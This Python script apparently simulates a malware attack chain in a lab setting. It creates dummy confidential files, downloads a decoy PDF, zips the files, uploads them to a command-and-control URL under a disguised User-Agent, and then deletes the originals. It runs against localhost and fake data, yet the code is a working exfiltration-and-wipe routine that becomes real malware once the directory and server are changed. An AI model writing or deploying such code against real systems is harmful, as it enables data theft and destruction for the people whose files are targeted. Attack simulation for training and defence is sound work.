import os
import time
import zipfile
import urllib.request

TARGET_DIR = os.path.join(os.getcwd(), "test_victim_files")
ZIP_PATH = os.path.join(os.getcwd(), "phantom_staging.zip")
C2_UPLOAD_URL = "http://127.0.0.1:5001/upload/phantom_staging.zip"
DECOY_URL = "http://127.0.0.1:5001/download/decoy.pdf"

def setup_dummy_files():
    os.makedirs(TARGET_DIR, exist_ok=True)
    files = {
        "Financial_Q3_Report.txt": "CONFIDENTIAL: Q3 Revenue = $1,250,000\nProject PhantomPacket Demo\n",
        "Employee_Contacts.csv": "Name,Role,Email\nAli,Analyst,ali@example.local\nSara,Lead,sara@example.local\n"
    }
    for name, content in files.items():
        path = os.path.join(TARGET_DIR, name)
        with open(path, "w", encoding="utf-8") as f:
            f.write(content)
    print(f"[+] Created dummy target files in: {TARGET_DIR}")

def run_simulation():
    # 1. Download decoy PDF
    print("[*] Downloading decoy document...")
    urllib.request.urlretrieve(DECOY_URL, "decoy_opened.pdf")
    time.sleep(1)

    # 2. Compress target files
    print("[*] Archiving target files into phantom_staging.zip...")
    with zipfile.ZipFile(ZIP_PATH, "w", zipfile.ZIP_DEFLATED) as zf:
        for root, _, filenames in os.walk(TARGET_DIR):
            for fname in filenames:
                full_path = os.path.join(root, fname)
                zf.write(full_path, arcname=fname)
    time.sleep(1)

    # 3. Exfiltrate via HTTP POST
    print(f"[*] Exfiltrating {ZIP_PATH} to C2 server...")
    with open(ZIP_PATH, "rb") as f:
        data = f.read()
    req = urllib.request.Request(
        C2_UPLOAD_URL,
        data=data,
        headers={"Content-Type": "application/zip", "User-Agent": "DocumentHelper/1.0"}
    )
    with urllib.request.urlopen(req) as resp:
        print(f"[+] Server Response: {resp.read().decode()}")
    time.sleep(1)

    # 4. Delete local target files & staging zip
    print("[!] Deleting original files locally...")
    for fname in os.listdir(TARGET_DIR):
        os.remove(os.path.join(TARGET_DIR, fname))
    if os.path.exists(ZIP_PATH):
        os.remove(ZIP_PATH)
    print("[✓] Simulation completed.")

if __name__ == "__main__":
    setup_dummy_files()
    run_simulation()